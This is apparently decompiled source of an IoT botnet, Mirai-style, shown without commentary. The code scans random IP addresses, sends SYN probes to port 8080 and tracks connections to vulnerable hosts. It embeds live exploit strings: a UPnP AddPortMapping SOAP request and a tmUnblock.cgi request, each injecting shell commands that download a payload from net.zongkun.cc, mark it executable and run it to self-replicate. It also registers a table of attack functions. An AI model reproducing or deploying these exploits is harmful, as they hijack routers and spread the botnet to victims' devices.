      uVar12 = 0;
      local_734 = 0;
      do {
        puVar14 = puVar9 + local_734 * 0x548;
        uVar15 = puVar14[2];
        if (uVar15 != 0) {
          if (DAT_0009750c - puVar14[1] < 6) {
            uVar1 = uVar15;
            if (uVar15 != 1) {
              uVar1 = uVar15 - 3;
            }
            if (uVar1 == 0 || (uVar15 == 1 || uVar15 - 3 == 1)) {
              iVar6 = FUN_000387b0();
              uVar15 = *puVar14;
              if ((int)uVar5 < (int)uVar15) {
                uVar5 = uVar15;
              }
              (&local_698)[iVar6] = (&local_698)[iVar6] | 1 << (uVar15 & 0x1f);
            }
            else {
              iVar6 = FUN_000387b0();
              uVar15 = *puVar14;
              if ((int)uVar12 < (int)uVar15) {
                uVar12 = uVar15;
              }
              local_730[iVar6 + 6] = local_730[iVar6 + 6] | 1 << (uVar15 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar9[local_734 * 0x548]);
            *puVar14 = 0xffffffff;
            puVar14[2] = 0;
            FUN_0001fcb0(puVar14 + 6,0x100);
          }
        }
        local_734 = local_734 + 1;
        puVar9 = DAT_0009a6e0;
      } while (local_734 < 0x80);
      if ((int)uVar5 <= (int)uVar12) {
        uVar5 = uVar12;
      }
      local_730[4] = 0;
      local_730[5] = 0;
      local_730[2] = 1;
      local_730[3] = 0;
      FUN_00037220(uVar5 + 1,local_730 + 6,&local_698,0,local_730 + 2);
      DAT_0009750c = FUN_000330ec(0);
      local_734 = 0;
      do {
        iVar6 = local_734;
        puVar9 = DAT_0009a6e0;
        puVar8 = DAT_0009a6e0 + local_734 * 0x548;
        if (DAT_0009a6e0[local_734 * 0x548] != -1) {
          iVar10 = FUN_000387b0();
          if (((&local_698)[iVar10] & 1 << (puVar9[iVar6 * 0x548] & 0x1f)) == 0) {
LAB_00011a38:
            iVar10 = FUN_000387b0();
            if (((local_730[iVar10 + 6] & 1 << (puVar9[iVar6 * 0x548] & 0x1f)) != 0) &&
               (puVar8[2] != 0)) {
              puVar3 = puVar8 + 6;
              do {
                if (puVar8[5] == 0x100) {
                  FUN_000317c0(puVar3,puVar8 + 0x16,0xc0);
                  puVar8[5] = 0xc0;
                }
                *piVar7 = 0;
                iVar10 = FUN_00011524(*puVar8,(int)puVar3 + puVar8[5],0x100 - puVar8[5],0x4000);
                if (iVar10 == 0) {
                  *piVar7 = 0x68;
LAB_00011d4c:
                  if (puVar8[2] != 3) {
                    FUN_00035324(*puVar8);
                    puVar9[iVar6 * 0x548] = 0xffffffff;
                    puVar8[2] = 0;
                    FUN_0001fcb0(puVar3,0x100);
                    break;
                  }
                  FUN_00035324(*puVar8);
                  FUN_0001141c(puVar8);
                }
                else {
                  if (iVar10 == -1) {
                    if (*piVar7 != 0xb) goto LAB_00011d4c;
                    break;
                  }
                  puVar8[5] = puVar8[5] + iVar10;
                  puVar8[1] = DAT_0009750c;
                  iVar10 = FUN_0001fbbc(puVar3);
                  *(undefined1 *)((int)puVar8 + iVar10 + 0x18) = 0;
                }
              } while (puVar8[2] != 0);
            }
          }
          else {
            local_730[1] = 4;
            local_730[0] = 0;
            iVar10 = FUN_00038090(puVar9[iVar6 * 0x548],1,4,local_730,local_730 + 1);
            if (iVar10 == 0 && local_730[0] == 0) {
              if (puVar8[2] != 3) {
                if (puVar8[2] != 4) {
                  puVar8[2] = 3;
                  goto LAB_00011a38;
                }
                FUN_00035324(puVar9[iVar6 * 0x548]);
                goto LAB_00011cd0;
              }
              puVar3 = puVar8 + 0x47;
              FUN_0001fc40(puVar3,
                           "POST /UD/?9 HTTP/1.1\r\nUser-Agent: r00ts3c-owned-you\r\nContent-Type: text/xml\r\nSOAPAction: urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping\r\n\r\n<?xml version=\"1.0\" ?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:AddPortMapping xmlns:u=\"urn:schemas-upnp-org:service:WANIPConnection:1\"><NewRemoteHost></NewRemoteHost><NewExternalPort>47449</NewExternalPort><NewProtocol>TCP</NewProtocol><NewInternalPort>44382</NewInternalPort><NewInternalClient>`>/tmp/.e && cd /tmp; >/var/dev/.e && cd /var/dev; wget http://net.zongkun.cc/NOJ8erabqt7i9P9UCednnsbagnXp3acYB3eLcuYK7K20hnl8ShnQv8uE2XLk3Z4Y -O adb; chmod 777 adb; sh adb; rm adb;`</NewInternalClient><NewEnabled>1</NewEnabled><NewPortMappingDescription>syncthing</NewPortMappingDescription><NewLeaseDuration>0</NewLeaseDuration></u:AddPortMapping></s:Body></s:Envelope>"
                          );
              uVar13 = puVar9[iVar6 * 0x548];
              uVar11 = FUN_0001fbbc(puVar3);
              FUN_00038424(uVar13,puVar3,uVar11,0x4000);
              FUN_0001fcb0(puVar3,0xa00);
              FUN_0001fcb0(puVar8 + 6,0x100);
              uVar11 = 4;
            }
            else {
              FUN_00035324(puVar9[iVar6 * 0x548]);
LAB_00011cd0:
              puVar9[iVar6 * 0x548] = 0xffffffff;
              uVar11 = 0;
            }
            puVar8[2] = uVar11;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x80);
LAB_00011740:
      unaff_r8 = DAT_0009750c;
    } while (DAT_0009750c == local_73c);
  } while( true );
}

// ---- FUN_00011e94 @ 00011e94 ----

void FUN_00011e94(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00011f98;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x400);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_00097540;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00011f98) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00011f9c @ 00011f9c ----

void FUN_00011f9c(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_00011fd4 @ 00011fd4 ----
void FUN_00011fd4(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  undefined4 *puVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  int iVar9;
  uint uVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  uint uVar13;
  undefined4 *puVar14;
  uint *puVar15;
  undefined1 *unaff_r11;
  int *local_75c;
  uint local_74c;
  undefined4 *local_748;
  uint local_744;
  int local_740;
  uint local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_00012994;
  local_734 = 0;
  DAT_00097570 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_00097570 || DAT_00097570 == -1) {
    if (local_2c != *DAT_00012994) {
      FUN_00038940();
    }
    return;
  }
  puVar14 = &DAT_00097540;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_00097540 = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x100,0xc00);
  puVar7 = DAT_0009a6e0 + 0x30000;
  puVar8 = DAT_0009a6e0;
  do {
    puVar8[2] = 0;
    puVar2 = puVar8 + 0x300;
    *puVar8 = 0xffffffff;
    puVar8 = puVar2;
  } while (puVar2 != puVar7);
  local_734 = 0x100;
  uVar3 = FUN_00038790(2,3,6);
  DAT_0009756c = uVar3;
  if (uVar3 != 0xffffffff) {
    uVar4 = FUN_000353dc(uVar3,3,0);
    FUN_000353dc(uVar3,4,uVar4 | 0x800);
    local_734 = 1;
    iVar5 = FUN_000385e0(DAT_0009756c,0,3,&local_734,4);
    if (iVar5 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_74c = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r11 = &DAT_00097544;
      DAT_00097544 = 0x45;
      DAT_00097546 = 0x2800;
      DAT_00097548 = FUN_0001c3dc();
      DAT_00097558 = (undefined2)uVar3;
      uVar3 = 0x18409;
      DAT_00097564 = DAT_00097564 & 0xf | 0x50;
      DAT_0009754c = 0x640;
      DAT_0009755a = 0x901f;
      DAT_00097566 = FUN_0001c3dc();
      DAT_00097565 = DAT_00097565 | 2;
      local_75c = &DAT_00097540;
      local_744 = 0x2000009d;
      local_740 = 0x55555556;
      goto LAB_000121c4;
    }
    FUN_00035324(DAT_0009756c);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar5 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r11 + 4) = uVar1;
      *(int *)(unaff_r11 + 0xc) = iVar5;
      do {
        do {
          while( true ) {
            uVar4 = FUN_0001c3dc();
            uVar13 = uVar4 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar3 >> uVar13 & 1) == 0) {
              uVar10 = (uVar4 << 0x10) >> 0x18;
LAB_00012568:
              if (uVar10 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar10 != 0xff) {
                  if (uVar10 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_0001258c;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = local_744 >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_0001258c;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_0001258c;
                    }
                  }
                  else if (0x13 < uVar10) goto LAB_0001258c;
                }
              }
              else if (0x7e < uVar10) goto LAB_0001258c;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar10 = (uVar4 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar10 == 0xa8));
        if (uVar10 < 0x10 || uVar13 != 0xac) goto LAB_00012568;
      } while (uVar10 < 0x20);
LAB_0001258c:
      uVar13 = uVar4 >> 0x18;
      iVar5 = thunk_FUN_0002257c();
      iVar9 = iVar5 + ((int)((ulonglong)((longlong)local_740 * (longlong)iVar5) >> 0x20) -
                      (iVar5 >> 0x1f)) * -3;
      if (iVar9 == 0) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0xac;
      }
      else if (iVar9 == 1) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x62;
      }
      else if (iVar9 == 2) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0xb8;
      }
      *(uint *)(unaff_r11 + 0x10) = local_73c;
      *(undefined2 *)(unaff_r11 + 10) = 0;
      uVar1 = FUN_00012e74(unaff_r11,0x14,(int)((longlong)local_740 * (longlong)iVar5));
      iVar5 = DAT_00012998;
      *(undefined2 *)(unaff_r11 + 10) = uVar1;
      *(undefined4 *)(unaff_r11 + 0x18) = *(undefined4 *)(unaff_r11 + 0x10);
      *(undefined2 *)(unaff_r11 + 0x16) = 0x901f;
      *(undefined2 *)(unaff_r11 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar5 + -0x14,iVar5,0x1400,0x14);
      *(undefined2 *)(unaff_r11 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r11 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r11 + 0x16),2);
      FUN_000384fc(DAT_0009756c,unaff_r11,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_748 = puVar14;
    } while (local_734 < 0x400);
    do {
      iVar5 = 0;
      piVar6 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar6 = 0;
          uVar4 = FUN_00038344(DAT_0009756c,auStack_618,0x5ea,0x4000,0,0);
          puVar8 = DAT_0009a6e0;
          if (((int)uVar4 < 1) || (*piVar6 == 0xb)) goto LAB_000122f8;
        } while ((((uVar4 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != -0x6fe1)) ||
                ((((local_602 != local_74c || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar4 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar4 * 0x1000000 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                 uVar4 >> 0x18)))));
        if (0xff < iVar5) break;
        puVar7 = DAT_0009a6e0 + iVar5 * 0x300;
        while (puVar7[2] != 0) {
          iVar5 = iVar5 + 1;
          puVar7 = puVar7 + 0x300;
          if (iVar5 == 0x100) goto LAB_000122f8;
        }
        puVar7[3] = local_60c;
        *(undefined2 *)(puVar7 + 4) = 0x901f;
        FUN_00011e94();
      }
LAB_000122f8:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar4 = 0;
      local_734 = 0;
      do {
        puVar15 = puVar8 + local_734 * 0x300;
        if (puVar15[2] != 0) {
          if (*local_75c - puVar15[1] < 6) {
            if (puVar15[2] - 1 < 3) {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar13 < (int)uVar10) {
                uVar13 = uVar10;
              }
              (&local_698)[iVar5] = (&local_698)[iVar5] | 1 << (uVar10 & 0x1f);
            }
            else {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar4 < (int)uVar10) {
                uVar4 = uVar10;
              }
              auStack_718[iVar5] = auStack_718[iVar5] | 1 << (uVar10 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar8[local_734 * 0x300]);
            *puVar15 = 0xffffffff;
            puVar15[2] = 0;
            FUN_0001fcb0(puVar15 + 6,0x400);
          }
        }
        local_734 = local_734 + 1;
        puVar8 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar4 < (int)uVar13) {
        uVar4 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar4 + 1,auStack_718,&local_698,0,&local_728);
      iVar5 = FUN_000330ec(0);
      local_734 = 0;
      *local_75c = iVar5;
      do {
        iVar5 = local_734;
        puVar8 = DAT_0009a6e0;
        puVar7 = DAT_0009a6e0 + local_734 * 0x300;
        if (DAT_0009a6e0[local_734 * 0x300] != -1) {
          iVar9 = FUN_000387b0();
          if (((&local_698)[iVar9] & 1 << (puVar8[iVar5 * 0x300] & 0x1f)) == 0) {
LAB_000124ac:
            iVar9 = FUN_000387b0();
            if (((auStack_718[iVar9] & 1 << (puVar8[iVar5 * 0x300] & 0x1f)) != 0) &&
               (puVar7[2] != 0)) {
              puVar14 = puVar7 + 6;
              do {
                if (puVar7[5] == 0x400) {
                  FUN_000317c0(puVar14,puVar7 + 0x16,0x3c0);
                  puVar7[5] = 0x3c0;
                }
                *piVar6 = 0;
                iVar9 = FUN_00011f9c(*puVar7,(int)puVar14 + puVar7[5],0x400 - puVar7[5],0x4000);
                if (iVar9 == 0) {
                  *piVar6 = 0x68;
LAB_000127e0:
                  if (puVar7[2] != 2) {
                    FUN_00035324(*puVar7);
                    puVar8[iVar5 * 0x300] = 0xffffffff;
                    puVar7[2] = 0;
                    FUN_0001fcb0(puVar14,0x400);
                    break;
                  }
                  FUN_00035324(*puVar7);
                  FUN_00011e94(puVar7);
                }
                else {
                  if (iVar9 == -1) {
                    if (*piVar6 != 0xb) goto LAB_000127e0;
                    break;
                  }
                  puVar7[5] = puVar7[5] + iVar9;
                  puVar7[1] = *local_75c;
                  iVar9 = FUN_0001fbbc(puVar14);
                  *(undefined1 *)((int)puVar7 + iVar9 + 0x18) = 0;
                }
              } while (puVar7[2] != 0);
            }
          }
          else {
            puVar14 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar9 = FUN_00038090();
            if (iVar9 == 0 && local_730 == 0) {
              if (puVar7[2] != 2) {
                if (puVar7[2] != 3) {
                  puVar7[2] = 2;
                  goto LAB_000124ac;
                }
                FUN_00035324(puVar8[iVar5 * 0x300]);
                goto LAB_00012764;
              }
              puVar2 = puVar7 + 0x106;
              FUN_0001fc40(puVar2,
                           "POST /tmUnblock.cgi cd /tmp; rm -rf WW3V1SRC.mpsl; wget http://net.zongkun.cc/qVSQOesWAbZm3ZgHxOJMwxEn2rowpplU6PCgQ9GLbtiSjraO39njPYMkSbOfARLk -O YkNet.mpsl;chmod 777 *;./YkNet.mpsl asus.selfrep"
                          );
              uVar11 = puVar8[iVar5 * 0x300];
              uVar12 = FUN_0001fbbc(puVar2);
              FUN_00038424(uVar11,puVar2,uVar12,0x4000,puVar14);
              FUN_0001fcb0(puVar2,0x7e8);
              FUN_0001fcb0(puVar7 + 6,0x400);
              FUN_00035324(puVar8[iVar5 * 0x300]);
              FUN_00011e94(puVar7);
              uVar12 = 3;
            }
            else {
              FUN_00035324(puVar8[iVar5 * 0x300]);
LAB_00012764:
              puVar8[iVar5 * 0x300] = 0xffffffff;
              uVar12 = 0;
            }
            puVar7[2] = uVar12;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_000121c4:
      puVar14 = (undefined4 *)*local_75c;
    } while (puVar14 == local_748);
  } while( true );
}

// ---- FUN_0001299c @ 0001299c ----

void FUN_0001299c(undefined1 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  uint uVar2;
  
  puVar1 = (undefined4 *)FUN_000300c0(1,8);
  uVar2 = (uint)DAT_00097578;
  *puVar1 = param_2;
  *(undefined1 *)(puVar1 + 1) = param_1;
  DAT_00097574 = FUN_0002f918(DAT_00097574,(uVar2 + 1) * 4);
  *(undefined4 **)(DAT_00097574 + (uint)DAT_00097578 * 4) = puVar1;
  DAT_00097578 = DAT_00097578 + 1;
  return;
}

// ---- FUN_000129fc @ 000129fc ----

undefined4 FUN_000129fc(void)

{
  FUN_0001299c(1,FUN_00014f54);
  FUN_0001299c(4,FUN_00015308);
  FUN_0001299c(9,&DAT_000144bc);
  FUN_0001299c(2,FUN_00013924);
  FUN_0001299c(3,FUN_00013ebc);
  FUN_0001299c(5,FUN_0001473c);
  FUN_0001299c(6,FUN_000149b8);
  FUN_0001299c(10,FUN_00012f74);
  FUN_0001299c(7,FUN_000144c0);
  FUN_0001299c(8,FUN_00013600);
  return 1;
}

// ---- FUN_00012aa8 @ 00012aa8 ----

void FUN_00012aa8(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4,
                 undefined1 param_5,undefined4 param_6)

{
  byte bVar1;
  uint uVar2;
  int iVar3;
  undefined4 uVar4;
  uint *puVar5;
  undefined2 *puVar6;
  undefined4 *puVar7;
  undefined2 *puVar8;
  int iVar9;
  undefined2 *puVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  undefined4 *puVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int *piVar18;
  ulonglong uVar19;
  
  iVar3 = FUN_00033878();
  if (0 < iVar3 || iVar3 == -1) {
    return;
  }
  FUN_0001c098();
  iVar3 = FUN_00033878();
  if (iVar3 == -1) {
LAB_00012b60:
    FUN_00022258(0);
  }
  else if (iVar3 != 0) {
    if (DAT_00097578 != 0) {
      piVar18 = (int *)(DAT_00097574 + -4);
      uVar16 = 0;
      do {
        piVar18 = piVar18 + 1;
        if (*(byte *)((undefined4 *)*piVar18 + 1) == param_2) {
          (**(code **)*piVar18)(param_3,param_4,param_5,param_6);
          break;
        }
        uVar16 = uVar16 + 1;
      } while (uVar16 != DAT_00097578);
    }
    goto LAB_00012b60;
  }
  uVar4 = FUN_00033e30();
  FUN_0001c098();
  FUN_0003482c(param_1);
  FUN_00021a80(uVar4,9);
  uVar19 = FUN_00022258(iVar3);
  iVar3 = (int)(uVar19 >> 0x20);
  puVar5 = (uint *)uVar19;
  if (uVar19 < 0x400000000) {
    return;
  }
  uVar16 = *puVar5;
  if (iVar3 == 4) {
    return;
  }
  uVar2 = puVar5[1];
  if (iVar3 == 5) {
    return;
  }
  bVar1 = *(byte *)((int)puVar5 + 5);
  uVar11 = (uint)bVar1;
  if (uVar11 == 0) {
    return;
  }
  uVar12 = iVar3 - 6;
  uVar15 = uVar11 * 5;
  if (uVar12 < uVar15) {
    return;
  }
  puVar14 = (undefined4 *)((int)puVar5 + 6);
  puVar6 = (undefined2 *)FUN_000300c0(uVar11,0x18);
  puVar7 = puVar14;
  puVar8 = puVar6;
  do {
    uVar4 = *puVar7;
    puVar10 = puVar8 + 0xc;
    *(undefined4 *)(puVar8 + 8) = uVar4;
    *(undefined4 *)(puVar8 + 2) = uVar4;
    *puVar8 = 2;
    *(undefined1 *)(puVar8 + 10) = *(undefined1 *)(puVar7 + 1);
    puVar7 = (undefined4 *)((int)puVar7 + 5);
    puVar8 = puVar10;
  } while (puVar6 + (short)(ushort)bVar1 * 0xc != puVar10);
  if (uVar12 == uVar15) {
    if (puVar6 == (undefined2 *)0x0) {
      return;
    }
    goto LAB_00012cb0;
  }
  uVar13 = (uint)*(byte *)((int)puVar14 + uVar15);
  if (uVar13 == 0) {
    puVar8 = (undefined2 *)0x0;
LAB_00012c40:
    puVar7 = (undefined4 *)FUN_0002165c();
    *puVar7 = 0;
    FUN_00012aa8(uVar16 << 0x18 | (uVar16 >> 8 & 0xff) << 0x10 | (uVar16 >> 0x10 & 0xff) << 8 |
                 uVar16 >> 0x18,(char)uVar2,uVar11,puVar6,uVar13,puVar8);
    if (puVar6 != (undefined2 *)0x0) {
LAB_00012c74:
      FUN_0002f648(puVar6);
    }
    puVar6 = puVar8;
    if (puVar6 == (undefined2 *)0x0) {
      return;
    }
    puVar8 = puVar6;
    if (uVar13 == 0) goto LAB_00012cb0;
  }
  else {
    iVar3 = uVar12 + uVar11 * -5 + -1;
    puVar8 = (undefined2 *)FUN_000300c0(uVar13,8);
    if (iVar3 == 0) {
      if (puVar6 != (undefined2 *)0x0) goto LAB_00012c74;
      if (puVar8 == (undefined2 *)0x0) {
        return;
      }
    }
    else {
      *(undefined1 *)(puVar8 + 2) = *(undefined1 *)((int)puVar14 + uVar15 + 1);
      if (iVar3 == 1) {
        if (puVar6 != (undefined2 *)0x0) {
          FUN_0002f648(puVar6);
        }
      }
      else {
        iVar9 = (int)puVar14 + uVar15 + 1;
        uVar15 = 0;
        while( true ) {
          uVar12 = (uint)*(byte *)(iVar9 + 1);
          iVar17 = iVar9 + 2;
          if (iVar3 + -2 < (int)uVar12) break;
          uVar4 = FUN_000300c0(uVar12 + 1,1);
          iVar3 = (iVar3 + -2) - uVar12;
          *(undefined4 *)(puVar8 + uVar15 * 4) = uVar4;
          uVar15 = uVar15 + 1;
          FUN_0001fc8c(uVar4,iVar17,uVar12);
          iVar9 = iVar17 + uVar12;
          if (uVar13 == uVar15) goto LAB_00012c40;
          if ((iVar3 == 0) ||
             (*(undefined1 *)(puVar8 + uVar15 * 4 + 2) = *(undefined1 *)(iVar17 + uVar12),
             iVar3 == 1)) break;
        }
        if (puVar6 != (undefined2 *)0x0) goto LAB_00012c74;
      }
    }
  }
  puVar6 = puVar8;
  uVar16 = 0;
  do {
    if (*(int *)(puVar6 + uVar16 * 4) != 0) {
      FUN_0002f648();
    }
    uVar16 = uVar16 + 1;
  } while (uVar13 != uVar16);
LAB_00012cb0:
  FUN_0002f648(puVar6);
  return;
}

// ---- FUN_00012b90 @ 00012b90 ----

void FUN_00012b90(uint *param_1,uint param_2)

{
  byte bVar1;
  uint uVar2;
  undefined2 *puVar3;
  undefined4 *puVar4;
  undefined2 *puVar5;
  undefined4 uVar6;
  int iVar7;
  undefined2 *puVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  undefined4 *puVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  
  if (param_2 < 4) {
    return;
  }
  uVar14 = *param_1;
  if (param_2 == 4) {
    return;
  }
  uVar2 = param_1[1];
  if (param_2 == 5) {
    return;
  }
  bVar1 = *(byte *)((int)param_1 + 5);
  uVar10 = (uint)bVar1;
  if (uVar10 == 0) {
    return;
  }
  param_2 = param_2 - 6;
  uVar13 = uVar10 * 5;
  if (param_2 < uVar13) {
    return;
  }
  puVar12 = (undefined4 *)((int)param_1 + 6);
  puVar3 = (undefined2 *)FUN_000300c0(uVar10,0x18);
  puVar4 = puVar12;
  puVar5 = puVar3;
  do {
    uVar6 = *puVar4;
    puVar8 = puVar5 + 0xc;
    *(undefined4 *)(puVar5 + 8) = uVar6;
    *(undefined4 *)(puVar5 + 2) = uVar6;
    *puVar5 = 2;
    *(undefined1 *)(puVar5 + 10) = *(undefined1 *)(puVar4 + 1);
    puVar4 = (undefined4 *)((int)puVar4 + 5);
    puVar5 = puVar8;
  } while (puVar3 + (short)(ushort)bVar1 * 0xc != puVar8);
  if (param_2 == uVar13) {
    if (puVar3 == (undefined2 *)0x0) {
      return;
    }
    goto LAB_00012cb0;
  }
  uVar11 = (uint)*(byte *)((int)puVar12 + uVar13);
  if (uVar11 == 0) {
    puVar5 = (undefined2 *)0x0;
LAB_00012c40:
    puVar4 = (undefined4 *)FUN_0002165c();
    *puVar4 = 0;
    FUN_00012aa8(uVar14 << 0x18 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                 uVar14 >> 0x18,(char)uVar2,uVar10,puVar3,uVar11,puVar5);
    if (puVar3 != (undefined2 *)0x0) {
LAB_00012c74:
      FUN_0002f648(puVar3);
    }
    puVar3 = puVar5;
    if (puVar3 == (undefined2 *)0x0) {
      return;
    }
    puVar5 = puVar3;
    if (uVar11 == 0) goto LAB_00012cb0;
  }
  else {
    iVar9 = param_2 + uVar10 * -5 + -1;
    puVar5 = (undefined2 *)FUN_000300c0(uVar11,8);
    if (iVar9 == 0) {
      if (puVar3 != (undefined2 *)0x0) goto LAB_00012c74;
      if (puVar5 == (undefined2 *)0x0) {
        return;
      }
    }
    else {
      *(undefined1 *)(puVar5 + 2) = *(undefined1 *)((int)puVar12 + uVar13 + 1);
      if (iVar9 == 1) {
        if (puVar3 != (undefined2 *)0x0) {
          FUN_0002f648(puVar3);
        }
      }
      else {
        iVar7 = (int)puVar12 + uVar13 + 1;
        uVar13 = 0;
        while( true ) {
          uVar16 = (uint)*(byte *)(iVar7 + 1);
          iVar15 = iVar7 + 2;
          if (iVar9 + -2 < (int)uVar16) break;
          uVar6 = FUN_000300c0(uVar16 + 1,1);
          iVar9 = (iVar9 + -2) - uVar16;
          *(undefined4 *)(puVar5 + uVar13 * 4) = uVar6;
          uVar13 = uVar13 + 1;
          FUN_0001fc8c(uVar6,iVar15,uVar16);
          iVar7 = iVar15 + uVar16;
          if (uVar11 == uVar13) goto LAB_00012c40;
          if ((iVar9 == 0) ||
             (*(undefined1 *)(puVar5 + uVar13 * 4 + 2) = *(undefined1 *)(iVar15 + uVar16),
             iVar9 == 1)) break;
        }
        if (puVar3 != (undefined2 *)0x0) goto LAB_00012c74;
      }
    }
  }
  puVar3 = puVar5;
  uVar14 = 0;
  do {
    if (*(int *)(puVar3 + uVar14 * 4) != 0) {
      FUN_0002f648();
    }
    uVar14 = uVar14 + 1;
  } while (uVar11 != uVar14);
LAB_00012cb0:
  FUN_0002f648(puVar3);
  return;
}

// ---- FUN_00012dd8 @ 00012dd8 ----

undefined4 FUN_00012dd8(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return param_4;
        }
        uVar1 = FUN_0001fcc0(*param_2,10);
        return uVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// ---- FUN_00012e28 @ 00012e28 ----

undefined4 FUN_00012e28(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  undefined8 uVar3;
  undefined4 local_14;
